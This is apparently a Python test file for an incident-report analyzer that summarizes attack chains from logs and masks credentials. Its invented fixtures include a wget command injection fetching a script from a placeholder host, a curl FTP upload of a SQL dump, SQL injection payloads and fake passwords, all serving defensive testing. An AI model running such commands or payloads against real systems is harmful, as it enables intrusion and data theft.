"""Stage 11.2 (I1-I6): the incident report, from the forest to the trees. Invented fixtures only (documentation
addresses, example values)."""
import html
import json
import re
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

from test_anomalies import EXT, access, build_case, iso  # noqa: E402
from test_mapper_stream import stream_copy  # noqa: E402

from voyager import analyzers  # noqa: E402

SECRET = "S3cretValue1"
KEYDATA = "MIIEowSECRETKEYDATA"
# the rest of a long log line around what a rule matched: not evidence, only the event
NOISE_A = "NOISEMARKA " + "queue=batch worker=alpha stage=prepare retries=0 " * 3
NOISE_B = "queue=batch worker=alpha stage=finish retries=0 " * 3 + "NOISEMARKB"
SLEEPS = [f"/p?id={i}%27%20AND%20SLEEP(5)--" for i in range(25)]


def build_chain(src):
    """build_case, plus: a command injection on web-01 that downloads from EXT, a credential in clear on web-01, an
    upload to EXT from db-01 (another source), a private key, and 25 distinct SQL injection payloads."""
    build_case(src)
    web = Path(src) / "seeds" / "01_ip" / "raw" / "web__access" / "part-0001.jsonl"
    rows = [access(41, 20, f"/cgi-bin/x.cgi?q=a;wget%20http://{EXT}/x.sh")]
    rows += [dict(access(41, 6, p), _raw=access(41, 6, p)["_raw"].replace("[x]", f"[x{i}]")) for i, p in enumerate(SLEEPS)]
    with web.open("a", encoding="utf-8") as f:
        f.write("".join(json.dumps(r) + "\n" for r in rows))
    d = Path(src) / "seeds" / "01_ip" / "raw" / "os__shell"
    d.mkdir(parents=True)
    (d / "node.json").write_text(json.dumps({"index": "os", "sourcetype": "shell"}), encoding="utf-8")
    shell = [{"_time": iso(41, 30), "host": "web-01", "index": "os", "sourcetype": "shell",
              "_raw": f"config db_password={SECRET} loaded"},
             {"_time": iso(42, 0), "host": "db-01", "index": "os", "sourcetype": "shell",
              "_raw": f"{NOISE_A} curl -T /tmp/a.sql ftp://{EXT}/ {NOISE_B}"},
             {"_time": iso(42, 10), "host": "db-01", "index": "os", "sourcetype": "shell",
              "_raw": f"-----BEGIN RSA PRIVATE KEY----- {KEYDATA}"}]
    (d / "part-0001.jsonl").write_text("".join(json.dumps(r) + "\n" for r in shell), encoding="utf-8")


class IncidentReportTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.mkdtemp()
        src = Path(cls.tmp) / "src"
        build_chain(src)
        cls.ed = Path(cls.tmp) / "case"
        stream_copy(src, cls.ed)
        cls.out = Path(cls.tmp) / "out"
        cls.out.mkdir()
        cls.an = analyzers.discover(None)["incident"]
        cls.summary = cls.an.analyze(cls.an.events(cls.ed), cls.out,
                                     {"title": "Case: Incident report", "entities_dir": str(cls.ed)})
        raw = (cls.out / "incident_report.html").read_text(encoding="utf-8")
        cls.html_raw = raw
        cls.html = html.unescape(re.sub(r"<[^>]+>", " ", raw))
        cls.html = re.sub(r"[ \t]+", " ", cls.html)
        cls.md = (cls.out / "incident_report.md").read_text(encoding="utf-8")

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def both(self):
        return (("html", self.html), ("md", self.md))

    def test_discovered_with_its_outputs(self):
        self.assertEqual(self.an.title, "Incident report")
        self.assertEqual(set(self.an.outputs), {"incident_report.html", "incident_report.md", "incident_events.xlsx",
                                                "incident_facts.json"})
        self.assertTrue(isinstance(self.summary, dict))

    def test_layers_from_the_forest_to_the_trees(self):
        for name, text in self.both():
            with self.subTest(name):
                pos = [text.find(h) for h in ("Summary", "Timeline", "Steps", "Anomalous activity", "Indicators",
                                              "Recommended actions", "Scope and limits")]
                self.assertTrue(all(p >= 0 for p in pos), pos)
                self.assertEqual(pos, sorted(pos))

    def summary_of(self, text):
        return text[text.find("Summary"):text.find("Timeline")]

    def test_summary_names_the_entry_point(self):
        for name, text in self.both():
            with self.subTest(name):
                # Z (owner, 2026-12-11): how it started is the scenario's first item, told in words: the key
                # address's spike on the web server, which the later steps on web-01 share an entity with
                line = next(x for x in self.summary_of(text).splitlines() if "How it started" in x)
                self.assertIn("2026-10-21 06:00", line)
                self.assertIn("spike", line)
                self.assertIn("web-01", line)
                self.assertIn("item 1 of What happened", line)

    def test_summary_answers_what_ran_leaked_and_left(self):
        # owner, 2026-12-10: tell how it was compromised, whether credentials leaked or only remote commands ran,
        # and what suspicious activity it triggered
        for name, text in self.both():
            with self.subTest(name):
                lines = self.summary_of(text).splitlines()

                def line(label):
                    return next(x for x in lines if label in x)
                self.assertIn("Command injection", line("Commands"))
                self.assertIn("web-01", line("Commands"))
                self.assertIn("db_password", line("Credentials in clear"))
                self.assertIn("private key", line("Credentials in clear"))
                self.assertIn("after the first command", line("Credentials in clear"))
                self.assertIn("ET WEB_SERVER SQL Injection Attempt: 1 alert (step 1).", line("IDS alerts"))
                self.assertNotIn("Not seen", self.summary_of(text))

    def test_summary_shows_the_command_and_whether_it_ran(self):
        # whether only remote commands ran is read from the command itself, not from a count of patterns; a command
        # injected in a request is an attempt, not one shown to have run
        for name, text in self.both():
            with self.subTest(name):
                cmd = next(x for x in self.summary_of(text).splitlines() if "Commands" in x)
                self.assertIn("1 event was sent in a request, not shown to have run", cmd)
                self.assertIn(html.escape(f"wget http://{EXT}/x.sh") if name == "html" else f"wget http://{EXT}/x.sh",
                              cmd)
                self.assertIn("in parameter q of /cgi-bin/x.cgi", cmd)   # where it sat: run, or only carried

    def test_credentials_are_named_with_the_host_they_appeared_on(self):
        # kinds and hosts listed apart paired db_password with db-01, where only the key appeared
        for name, text in self.both():
            with self.subTest(name):
                cred = next(x for x in self.summary_of(text).splitlines() if "Credentials in clear" in x)
                self.assertIn("db_password on web-01", cred)
                self.assertIn("private key on db-01", cred)

    def test_data_taken_out_shows_what_left_and_where(self):
        # the rule's title said a tool may have run, not what was taken or where it went
        for name, text in self.both():
            with self.subTest(name):
                out = next(x for x in self.summary_of(text).splitlines() if "Data taken out" in x)
                self.assertIn(f"curl -T /tmp/a.sql ftp://{EXT}/", out)
                self.assertNotIn("50.0 MB", out)       # 14.4: a byte spike is a change, not data taken out
                self.assertNotIn("Dump, archive or upload tool", out)
                self.assertNotIn("…", out)

    def test_sources_read_include_the_sources_of_every_step(self):
        for name, text in self.both():
            with self.subTest(name):
                read = next(x for x in text[text.find("Scope and limits"):].splitlines() if "Sources read" in x)
                self.assertIn("os · shell", read)

    def test_a_single_moment_is_one_time_not_a_range(self):
        for name, text in self.both():
            with self.subTest(name):
                cmd = next(x for x in self.summary_of(text).splitlines() if "Commands" in x)
                self.assertIn("at 2026-10-21 17:20:00 UTC", cmd)
                self.assertNotIn("to 2026-10-21 17:20:00 UTC", cmd)
                self.assertIn("when: 2026-10-21 17:00:00 UTC; 1 event", text)

    def test_spikes_and_new_sources_are_context_not_steps(self):
        for name, text in self.both():
            with self.subTest(name):
                steps = text[text.find("## Steps") if name == "md" else text.find("Steps"):
                             text.find("Anomalous activity")]
                self.assertNotIn("Event spike", steps)
                self.assertNotIn("New source", steps)
                ctx = text[text.find("Anomalous activity"):text.find("Indicators")]
                self.assertIn("Event spike", ctx)
                self.assertIn("New source", ctx)
                change = next(x for x in self.summary_of(text).splitlines() if "Changes in the period" in x)
                self.assertIn("C1", change)
                self.assertIn("C2", change)

    def test_context_detail_does_not_repeat_the_when_column(self):
        # field digest v8: "+X | ... | first event <time>, N h after the period starts; ..."
        for name, text in self.both():
            with self.subTest(name):
                ctx = text[text.find("Anomalous activity"):text.find("Indicators")]
                self.assertIn("busiest hour of its first day", ctx)
                self.assertNotIn("first event 20", ctx)
                self.assertNotIn("after the period starts", ctx)

    def test_volume_in_bytes_not_events(self):
        for name, text in self.both():
            with self.subTest(name):
                self.assertNotIn("50,000,000 events", text)
                self.assertIn("50.0 MB", text)

    def test_phases_in_kill_chain_order(self):
        for name, text in self.both():
            with self.subTest(name):
                chain = text[text.find("Timeline"):text.find("Steps")]
                order = ["Initial access", "Execution", "Credential access", "Collection and exfiltration"]
                pos = [chain.find(p) for p in order]
                self.assertTrue(all(p >= 0 for p in pos), list(zip(order, pos)))
                self.assertEqual(pos, sorted(pos))

    def test_links_state_their_evidence(self):
        for name, text in self.both():
            with self.subTest(name):
                steps = text[text.find("Steps"):text.find("Context")]
                # the command injection and the upload both hold EXT: the only "most likely" link
                self.assertEqual(len(re.findall(r"most likely led to", steps)), 1, steps)
                line = next(x for x in steps.splitlines() if "most likely led to" in x)
                self.assertIn(EXT, line)
                self.assertIn("Command injection", line)
                # the SQL injection and the command injection share only the host
                self.assertIn("on the same host web-01", steps)
                self.assertIn("followed", steps)

    def test_every_payload_decoded_and_none_capped(self):
        for name, text in self.both():
            with self.subTest(name):
                self.assertIn("UNION SELECT password FROM users", text)
                self.assertIn(f"wget http://{EXT}/x.sh", text)
                for i in range(25):
                    self.assertIn(f"{i}' AND SLEEP(5)--", text)
                self.assertIn("ET WEB_SERVER SQL Injection Attempt", text)

    def test_credentials_and_keys_masked(self):
        # Release 13.1 (L2): values in clear appear only in "Credentials found", the key material nowhere
        html_rest = re.sub(r"<h2>Credentials found</h2>.*?</table>", "", self.html_raw, flags=re.S)
        a = self.md.find("## Credentials found")
        md_rest = self.md[:a] + self.md[self.md.find("\n## ", a + 1):]
        self.assertGreaterEqual(a, 0)
        self.assertIn(SECRET, self.md[a:])
        for name, text in (("html", html_rest), ("md", md_rest)):
            with self.subTest(name):
                self.assertNotIn(SECRET, text)
                self.assertNotIn(KEYDATA, text)
        for name, text in (("html", self.html_raw), ("md", self.md)):
            with self.subTest(name):
                self.assertNotIn(KEYDATA, text)
                self.assertIn("db_password=", text)
                self.assertIn("BEGIN RSA PRIVATE KEY", text)

    def test_indicators_listed_without_the_investigated_value(self):
        for name, text in self.both():
            with self.subTest(name):
                ind = text[text.find("Indicators"):text.find("Recommended actions")]
                self.assertIn(EXT, ind)
                self.assertIn("db-01", ind)
                self.assertNotIn("203.0.113.7", ind)
                if name == "md":                              # grouped by the steps that hold them
                    self.assertIn("| 3, 5 | ip |", ind)

    def test_scope_states_criteria_and_inference(self):
        for name, text in self.both():
            with self.subTest(name):
                scope = text[text.find("Scope and limits"):]
                self.assertIn("web · access", scope)
                self.assertIn("UNION SELECT", scope)          # the SQL injection rule's criterion
                self.assertIn("inferred", scope)

    def test_evidence_is_what_matched_not_the_whole_event(self):
        # owner, 2026-12-10: the steps showed every related event in full, not the relevant part
        for name, text in self.both():
            with self.subTest(name):
                steps = text[text.find("Steps"):text.find("Indicators")]
                self.assertIn(f"curl -T /tmp/a.sql ftp://{EXT}/", steps)
                self.assertNotIn("NOISEMARK", steps)
                self.assertNotIn("Events (", steps)

    def test_payloads_isolated_and_grouped_by_pattern(self):
        # owner, 2026-12-10: isolate the payloads first, not the raw event, so the pattern shows without reading
        for name, text in self.both():
            with self.subTest(name):
                steps = text[text.find("Steps"):text.find("Indicators")]
                self.assertNotIn("HTTP/1.1", steps)                     # the parameter's value, not the request
                self.assertRegex(steps, r"25x\W+N' AND SLEEP\(N\)--")   # 25 payloads, one pattern
                self.assertRegex(steps, r"in parameter id of /p,")
                self.assertIn("1' UNION SELECT password FROM users--", steps)

    def test_a_patterns_payloads_are_folded_in_the_markdown(self):
        # less is better: the pattern line already says 25 distinct payloads; each stays one click away
        steps = self.md[self.md.find("## Steps"):self.md.find("## Context")]
        fold = steps[steps.find("<details>"):steps.find("</details>")]
        self.assertIn("<summary>The 25 payloads</summary>", fold)
        for i in range(25):
            self.assertIn(f"{i}' AND SLEEP(5)--", fold)

    def test_a_fold_does_not_repeat_what_its_payloads_share(self):
        # less is better: 25 lines of "1x, first <same time>" repeat what the pattern line already says
        steps = self.md[self.md.find("## Steps"):self.md.find("## Context")]
        fold = steps[steps.find("<details>"):steps.find("</details>")]
        self.assertNotIn("x, first", fold)
        self.assertIn("- `7' AND SLEEP(5)--`", fold)
        hfold = self.html_raw[self.html_raw.find("The 25 payloads"):]
        hfold = hfold[:hfold.find("</details>")]
        self.assertNotIn("x, first", hfold)
        self.assertIn("7&#x27; AND SLEEP(5)--", hfold.replace("&#39;", "&#x27;"))

    def test_scope_lines_end_with_a_period(self):
        scope = self.md[self.md.find("## Scope and limits"):]
        self.assertRegex(scope, r"- Sources read: [^\n]*\.\n")
        for line in scope.splitlines()[1:]:          # the criteria too
            if line.startswith("- "):
                self.assertTrue(line.endswith("."), line)

    def test_context_action_names_the_context_table(self):
        acts = self.md[self.md.find("## Recommended actions"):self.md.find("## Scope")]
        self.assertNotIn("Spread", acts)
        self.assertIn("- New sources and spikes: ", acts)

    def test_whole_events_in_a_folded_appendix(self):
        tail = self.html[self.html.find("Scope and limits"):]
        self.assertIn("Events behind each step", tail)
        self.assertIn("NOISEMARKA", tail)
        self.assertIn("NOISEMARKB", tail)
        self.assertRegex(self.html_raw, r'<section class="events">')
        self.assertIn(".events{display:none}", self.html_raw)          # a printed or shared PDF leaves them out

    def test_html_needs_no_script(self):
        self.assertNotIn("<script", self.html_raw.lower())
        self.assertIn("<details", self.html_raw)


class EvidenceTextTest(unittest.TestCase):
    """Field digest, 2026-12-10: an Authorization header kept its credential (the scheme word was masked), and a
    match followed by one long token showed no context at all."""

    def test_a_process_record_shows_the_command_line_it_ran(self):
        # field digest v6: an audit record of a shell read `… /bin/bash","pid":N}},"EXECVE":{"argc":N,"A …`
        from voyager.analyzers import incident
        raw = json.dumps({"ID": "1764590000.123:456", "SYSCALL": {"exe": "/bin/bash", "pid": 3473184, "uid": 33},
                          "EXECVE": {"argc": 3, "ARGV": ["bash", "-c", "id; uname -a"]}})
        self.assertEqual(incident.isolate(raw, "web.cmd"), ("bash -c id; uname -a", "run as a process"))

    def test_the_credential_after_an_auth_scheme_is_masked(self):
        from voyager.analyzers import incident
        cred = "dXNlcjpwYXNzd29yZDEyMzQ1Njc4OTA="
        for text in (f"curl -H 'Authorization: Basic {cred}' https://example.com/",
                     f'"authorization":"Bearer {cred}"', f"header Bearer {cred} sent",
                     # field digest v6: a scheme the mask did not know kept the credential after it
                     f"curl, -sk, -H, Authorization: ApiKey {cred}, https://example.com/",
                     f"Authorization: Custom-Scheme {cred}"):
            with self.subTest(text=text):
                out = incident.mask(text)
                self.assertNotIn(cred, out)
                self.assertIn("****", out)

    def test_a_secret_joined_to_the_account_in_a_user_field_is_masked(self):
        from voyager.analyzers import incident
        # field digest 23: '"username":"<account>:<secret>"' kept the secret after the account's colon
        for text, kept in (('{"password":"x1","username":"jdoe:Summer2026q"}', '"username":"jdoe:****"'),
                           ("login=svc-app:9f8e7d6c5b4a&x=1", "login=svc-app:****"),
                           ('"user": "CORP\\\\jdoe:Summer2026q"', '"user": "CORP\\\\jdoe:****"')):
            with self.subTest(text=text):
                out = incident.mask(text)
                self.assertNotIn("Summer2026q", out)
                self.assertNotIn("9f8e7d6c5b4a", out)
                self.assertIn(kept, out)
        self.assertEqual(incident.mask('"user":"jdoe"'), '"user":"jdoe"')

    def test_a_match_outside_the_request_line_is_not_the_request(self):
        # field digest: a command in a POST body showed as "/v1/chat/completions in the request"
        from voyager.analyzers import incident
        raw = 'POST /v1/chat/completions HTTP/1.1 body={"cmd":"x; /bin/sh -c id"}'
        payload, where = incident.isolate(raw, "web.cmd")
        self.assertIn("/bin/sh -c id", payload)
        self.assertNotIn("/v1/chat/completions", payload)
        # a command carried by a request is not one that ran: the request that carried it stays named
        self.assertEqual(where, "outside the URL of POST /v1/chat/completions")

    def test_a_structured_request_record_names_the_request_that_carried_a_match(self):
        # field digest v9: 12 of 14 command matches in JSON request records (method and uri fields, no request line)
        # said nothing of where they sat, so commands sent in a request body read as commands run
        from voyager.analyzers import incident
        rec = {"@timestamp": "2026-10-21T17:00:00Z", "client_ip": "203.0.113.7", "host": "api.example.org",
               "method": "POST", "uri": "/v1/chat/completions", "action": "allowed", "user_agent": "python/3"}
        payload, where = incident.isolate(json.dumps(dict(rec, body="text x; /bin/sh -c id")), "web.cmd")
        self.assertIn("/bin/sh -c id", payload)
        self.assertEqual(where, "outside the URL of POST /v1/chat/completions")
        payload, where = incident.isolate(json.dumps(dict(rec, uri="/run?q=a;wget http://203.0.113.9/x")),
                                          "web.cmd")
        self.assertEqual((payload, where), ("a;wget http://203.0.113.9/x", "in parameter q of /run"))

    def test_an_upload_match_is_one_command(self):
        # field digest v9: "curl ... -T" matched from the first curl of a long field to a later command's upload,
        # and the evidence was the whole span
        from voyager.analyzers import incident
        text = ("history: curl -sk https://example.org/a -o /tmp/a; ls -la /tmp; " + "echo step; " * 30
                + "curl -T /tmp/a.sql ftp://203.0.113.9/ done")
        out = incident.excerpt(text, "leak.tool")
        self.assertTrue(out.startswith("… curl -T /tmp/a.sql"), out)

    def test_escaped_line_breaks_read_as_spaces(self):
        # field digest: a JSON body inside a JSON event showed "python3 -V\\n[2] /usr/bin/perl"
        from voyager.analyzers import incident
        out = incident.excerpt('{"m":"x; python3 -V\\n[2] /usr/bin/perl -e 1\\\\n- next"}', "web.cmd")
        self.assertIn("python3 -V [2] /usr/bin/perl -e 1 - next", out)

    def test_escaping_backslashes_read_as_one(self):
        # field digest v12: a JSON body inside a JSON event showed "-u, corp\\\\\\\\\\\\\\\\jdoe:****"
        from voyager.analyzers import incident
        out = incident.excerpt('{"m":"curl, -u, corp' + "\\" * 16 + 'jdoe:S3cretPass1, https://example.org/"}',
                               "leak.secret")
        self.assertIn("-u, corp\\jdoe:****", out)

    def test_windows_paths_keep_their_backslashes(self):
        from voyager.analyzers import incident
        out = incident.excerpt(r"run cmd /c dir C:\new\tools\n1", "web.cmd")
        self.assertIn(r"C:\new\tools\n1", out)

    def test_context_kept_when_no_space_follows_the_match(self):
        from voyager.analyzers import incident
        text = "x /bin/bash," + ",".join(f"arg{i}" for i in range(40))
        out = incident.excerpt(text, "web.cmd")
        self.assertIn("/bin/bash,arg0,arg1", out)
        self.assertLess(len(out), len(text))


class SummaryPartsTest(unittest.TestCase):
    def step(self, n, title, patterns=()):
        return {"n": n, "f": {"title": title, "t0": 0}, "patterns": [{"items": [(p, 1, 0) for p in patterns]}]}

    def test_a_link_names_its_most_specific_indicator_and_counts_the_rest(self):
        from voyager.analyzers import incident
        s = self.step(2, "Command injection")
        s["link"] = {"kind": "indicator", "step": self.step(1, "SQL injection"), "gap": 600,
                     "shared": ["203.0.113.9", "198.51.100.1", "example.org"]}
        text = incident.link_sentence(s)
        self.assertIn("both hold 203.0.113.9 and 2 other shared indicators (listed under indicators).", text)
        self.assertNotIn("198.51.100.1", text)

    def test_commands_are_told_apart_by_how_they_were_seen(self):
        # owner: tell whether commands ran or the account was only used for remote calls; field digest v9 mixed
        # processes a host ran with commands sent in request bodies under one "Commands run"
        from voyager.analyzers import incident

        def g(text, count, where):
            return {"pattern": text, "items": [(text, count, 0)], "count": count, "where": where}
        s = {"n": 2, "f": {"title": "Command injection", "t0": 0},
             "patterns": [g("curl -s x", 4, "run as a process"), g("id", 1, "run as a process"),
                          g("a; id", 2, "outside the URL of POST /v1/x"), g("b | sh", 1, "")]}
        self.assertEqual(incident.how_commands_were_seen([s]),
                         '5 events ran as processes, most common "curl -s x" and 1 other pattern; 2 events were sent '
                         'in requests, not shown to have run: "a; id" outside the URL of POST /v1/x; 1 event was '
                         'seen in a log: "b | sh"')

    def test_ids_alerts_are_not_commands(self):
        # field digest v12: IDS alerts of the execution and persistence phases were counted under "Commands" as
        # commands seen in logs; they have their own line
        from voyager.analyzers import incident

        def st(n, rule, title, phase, sigs=None):
            g = {"pattern": f"p{n}", "items": [(f"p{n}", 1, 0)], "count": 1, "where": "run as a process"}
            return {"n": n, "phase": phase, "hosts": ["web-01"], "sigs": sigs or {}, "patterns": [g],
                    "f": {"title": title, "rule": rule, "t0": 100.0 + n, "t1": None, "source": "os · shell"}}
        steps = [st(1, "web.cmd", "Command injection", "execution"),
                 st(2, "ids.alert", "IDS alert", "execution", {"Exec in HTTP POST": 3})]
        lines = dict(incident.summary({}, {"steps": steps, "context": [], "entry": None, "sign": None}))
        self.assertIn("(step 1)", lines["Commands"])
        self.assertNotIn("IDS alert", lines["Commands"])
        self.assertIn("Exec in HTTP POST: 3 alerts (step 2).", lines["IDS alerts"])

    def test_credential_kinds_are_named_from_the_masked_evidence(self):
        from voyager.analyzers import incident
        s = self.step(1, "Credentials in clear", ["curl -H 'Authorization: Basic ****' http://example.org/",
                                                   "key AKIA**** app_pass=****", "[key material removed]"])
        self.assertEqual(incident.cred_kinds([s]),
                         ["Authorization header", "app_pass", "access key ID", "private key"])
        s = self.step(1, "Credentials in clear", [incident.mask("-H, Authorization: ApiKey dXNlcjpwYXNzd29yZDEyMzQ=")])
        self.assertEqual(incident.cred_kinds([s]), ["Authorization header"])

    def test_a_command_line_password_is_masked_and_named_by_its_account(self):
        # field digest v9, 2026-12-10: the account's password given to curl -u showed in clear, as a command only
        from voyager.analyzers import incident
        text = incident.mask("curl -s --ntlm -u CORP\\jdoe:Winter2026@x -H Host: example.org https://example.org/")
        self.assertNotIn("Winter2026", text)
        self.assertIn("-u CORP\\jdoe:**** -H", text)
        s = self.step(1, "Credential in clear", [text])
        self.assertEqual(incident.cred_kinds([s]), ["password of CORP\\jdoe"])

    def test_a_password_field_is_named_by_the_account_beside_it(self):
        # field digest v21: '… password":"****","username":"x:…' read "password on <hosts>", no account named
        from voyager.analyzers import incident
        s = self.step(1, "Credential in clear", ['… password":"****","username":"jdoe:0a1b2c3d4e5f60 …',
                                                  'user=asmith&passwd=**** HTTP/1.1', "db_password=****"])
        self.assertEqual(incident.cred_kinds([s]), ["password of jdoe", "passwd of asmith", "db_password"])

    def test_a_pattern_keeps_the_hosts_of_each_payload(self):
        from voyager.analyzers import incident
        gs = incident.patterns({("curl -u a1:**** x", "run as a process"): [2, 5.0, {"app-01"}],
                                ("curl -u a2:**** x", "run as a process"): [1, 6.0, {"web-01", "app-01"}]})
        self.assertEqual(gs[0]["hosts_of"], {"curl -u a1:**** x": ["app-01"], "curl -u a2:**** x": ["app-01", "web-01"]})

    def test_a_credential_is_named_with_the_hosts_of_its_own_evidence(self):
        # synthetic render, 11.15: a step's curl -u on app-01 and its db_password on web-01 both read "on app-01,
        # web-01": the hosts were the step's, not the evidence's
        from voyager.analyzers import incident
        s = {"n": 1, "hosts": ["app-01", "web-01"],
             "patterns": [{"items": [("curl -u CORP\\jdoe:**** x", 1, 0), ("db_password=****", 1, 0)],
                           "hosts_of": {"curl -u CORP\\jdoe:**** x": ["app-01"], "db_password=****": ["web-01"]}}]}
        self.assertEqual(incident.creds_by_host([s]), "password of CORP\\jdoe on app-01, db_password on web-01")

    def test_credentials_are_told_by_where_they_were_disclosed(self):
        # owner, 2026-12-11: credentials in clear are sensitive, but not the same depending on where they were
        # disclosed: the record that showed each one (a command line, a request, a log) says who had it and who can
        # read it
        from voyager.analyzers import incident

        def st(n, src, t0, where, payload, host):
            g = {"pattern": payload, "where": where, "count": 1, "first": t0, "items": [(payload, 1, t0)],
                 "hosts_of": {payload: [host]}}
            return {"n": n, "phase": "credentials", "hosts": [host], "sigs": {}, "patterns": [g],
                    "f": {"title": "Credential in clear", "rule": "leak.secret", "t0": t0, "t1": None, "source": src}}
        steps = [st(1, "app · json", 100.0, "", 'password":"****","username":"jdoe', "db-01"),
                 st(2, "os · shell", 200.0, "run as a process", "curl -u CORP\\asmith:**** x", "app-01"),
                 st(3, "web · waf", 300.0, "outside the URL of POST /api", "curl -u CORP\\asmith:**** y", "web-01"),
                 st(4, "web · proxy", 400.0, "in parameter key of /x", "api_key=****", "web-02")]
        line = dict(incident.summary({}, {"steps": steps, "context": [], "entry": None, "sign": None}))[
            "Credentials in clear"]
        parts = line.split("; ")
        self.assertTrue(parts[0].startswith("in log records of app · json, written into those logs (anyone who can "
                                            "read them has it): password of jdoe on db-01"), parts[0])
        self.assertTrue(parts[1].startswith("on process command lines logged by os · shell, held by whoever ran them "
                                            "(visible to other users of the host while they run, and kept in its "
                                            "audit logs and shell history): password of CORP\\asmith on app-01"),
                        parts[1])
        self.assertTrue(parts[2].startswith("in request bodies or headers logged by web · waf, held by whoever sent "
                                            "them (kept only where request bodies are logged): password of "
                                            "CORP\\asmith on web-01"), parts[2])
        self.assertTrue(parts[3].startswith("in request URLs logged by web · proxy, held by whoever sent them (kept in "
                                            "the logs of every server and proxy they passed): api_key on web-02"),
                        parts[3])
        self.assertIn("first at", parts[4])

    def test_an_account_named_in_two_cases_is_one_credential(self):
        # field digest v13: CORP\x and corp\x, the same Windows account, were two credentials
        from voyager.analyzers import incident
        s = self.step(1, "Credential in clear", ["curl -u CORP\\jdoe:**** x", "curl -u corp\\jdoe:**** y"])
        self.assertEqual(incident.cred_kinds([s]), ["password of CORP\\jdoe"])

    def test_a_password_in_a_command_step_is_a_credential_in_clear(self):
        # field digest v13: the investigated account's password, given to curl -u in processes of a "Command
        # injection" step, was missing from "Credentials in clear": did it leak the passwords?
        from voyager.analyzers import incident
        g = {"pattern": "curl -u CORP\\jdoe:**** x", "items": [("curl -u CORP\\jdoe:**** x", 4, 0)], "count": 4,
             "where": "run as a process"}
        s = {"n": 1, "phase": "execution", "hosts": ["app-01"], "sigs": {}, "patterns": [g],
             "f": {"title": "Command injection", "rule": "web.cmd", "t0": 100.0, "t1": None, "source": "os · shell"}}
        lines = dict(incident.summary({}, {"steps": [s], "context": [], "entry": None, "sign": None}))
        self.assertIn("password of CORP\\jdoe on app-01", lines["Credentials in clear"])
        self.assertIn("(step 1)", lines["Commands"])
        self.assertNotIn("credentials", lines.get("Not seen", ""))
        self.assertNotIn("after the first command", lines["Credentials in clear"])   # given to it, not after it


class AlertPhaseTest(unittest.TestCase):
    def test_an_alert_names_the_phase_its_signature_describes(self):
        # field digest v8: a web shell command, a runtime exec and a cmdlet in a response read "Other network alerts"
        from voyager.analyzers import incident
        cases = {"Webshell command =dir%20": "persistence",
                 "Inbound Java Runtime Exec in HTTP POST": "execution",
                 "Powershell ScheduledTasks cmdlet Get-ScheduledTask command in HTTP Body Response": "execution",
                 "bin bash base64 encoded Remote Code Execution": "access",
                 "Possible port scan": "probing",
                 "Known botnet beacon": "c2",
                 "Unusual TLS version": "network"}
        got = {sig: incident.phase_of({"rule": "ids.alert", "signature": sig}) for sig in cases}
        self.assertEqual(got, cases)


class IndicatorGroupsTest(unittest.TestCase):
    def test_values_held_by_the_same_steps_share_one_row(self):
        # field digest: 665 indicator rows, 261 of them held by the same two steps
        from voyager.analyzers import incident
        inds = {("ip", "203.0.113.9"): {"ts": [5], "steps": [1, 2]}, ("ip", "198.51.100.1"): {"ts": [2], "steps": [1, 2]},
                ("url", "http://example.org/a"): {"ts": [3], "steps": [2]}}
        self.assertEqual(incident.indicator_groups(inds),
                         [((1, 2), "ip", 2, 5, ["198.51.100.1", "203.0.113.9"]), ((2,), "url", 3, 3, ["http://example.org/a"])])


class ShellCommandTest(unittest.TestCase):
    def test_commands_only_seen_as_processes_are_not_called_injection(self):
        # field digest v13: processes running curl through /bin/sh read "How it started: Command injection"; a process
        # record shows a command that ran, not one injected through a request
        from voyager.analyzers import incident
        proc = json.dumps({"ID": "1764590000.1:4", "SYSCALL": {"exe": "/bin/sh", "pid": 7}, "EXECVE": {"argc": 3, "ARGV": [
            "/bin/sh", "-c", "curl -s -u CORP\\jdoe:Winter2026x https://example.org/"]}})
        req = f"GET /cgi-bin/x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1"

        def f(i, hits):
            return {"id": f"d{i}", "rule": "web.cmd", "title": "Command injection", "source": "os", "t0": 100 * i,
                    "t1": None, "count": len(hits), "sev": "high", "criterion": "", "detail": "", "hits": hits}
        res = {"hits": [{"t": 100, "host": "app-01", "raw": proc}, {"t": 200, "host": "web-01", "raw": req}],
               "findings": [f(1, [0]), f(2, [1])]}
        steps = incident.build(res, set())["steps"]
        self.assertEqual([s["f"]["title"] for s in steps], ["Shell command", "Command injection"])
        self.assertEqual(res["findings"][0]["title"], "Command injection")      # the analyzer's own result is kept

    def test_one_rule_is_one_criterion_under_both_titles(self):
        # synthetic render, 11.18: Scope listed "Criterion: Command injection" and "Criterion: Shell command" with the
        # same text
        from voyager.analyzers import incident
        proc = json.dumps({"ID": "1764590000.1:4", "SYSCALL": {"exe": "/bin/sh", "pid": 7}, "EXECVE": {"argc": 3, "ARGV": [
            "/bin/sh", "-c", "curl -s https://example.org/"]}})
        req = f"GET /cgi-bin/x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1"
        res = {"hits": [{"t": 100, "host": "app-01", "raw": proc}, {"t": 200, "host": "web-01", "raw": req}],
               "findings": [{"id": f"d{i}", "rule": "web.cmd", "title": "Command injection", "source": "os",
                             "t0": 100 * i, "t1": None, "count": 1, "sev": "high", "criterion": "a shell chained",
                             "detail": "", "hits": [i - 1]} for i in (1, 2)]}
        crit = [(k, v) for k, v in incident.scope(res, incident.build(res, set())) if k.startswith("Criterion")]
        self.assertEqual(crit, [("Criterion: Command injection, Shell command", "a shell chained.")])


class SameEventsTest(unittest.TestCase):
    def test_steps_matching_the_same_events_say_so(self):
        # field digest: an IDS alert, a command and a credential were the same requests, told as one step leading to
        # the next "0 s later" with a list of shared addresses
        from voyager.analyzers import incident
        raw = f'POST /v1/x HTTP/1.1 {{"q":"a; wget http://{EXT}/x.sh","password":"hunter22"}}'
        other = f'GET /y?z=1 HTTP/1.1 from {EXT}'

        def f(i, rule, title, hits):
            return {"id": f"d{i}", "rule": rule, "title": title, "source": "web", "t0": 100, "t1": 200, "count": len(hits),
                    "sev": "high", "criterion": "", "detail": "", "hits": hits}
        res = {"hits": [{"t": 100, "host": "web-01", "raw": raw}, {"t": 200, "host": "web-01", "raw": raw},
                        {"t": 150, "host": "web-01", "raw": other}],
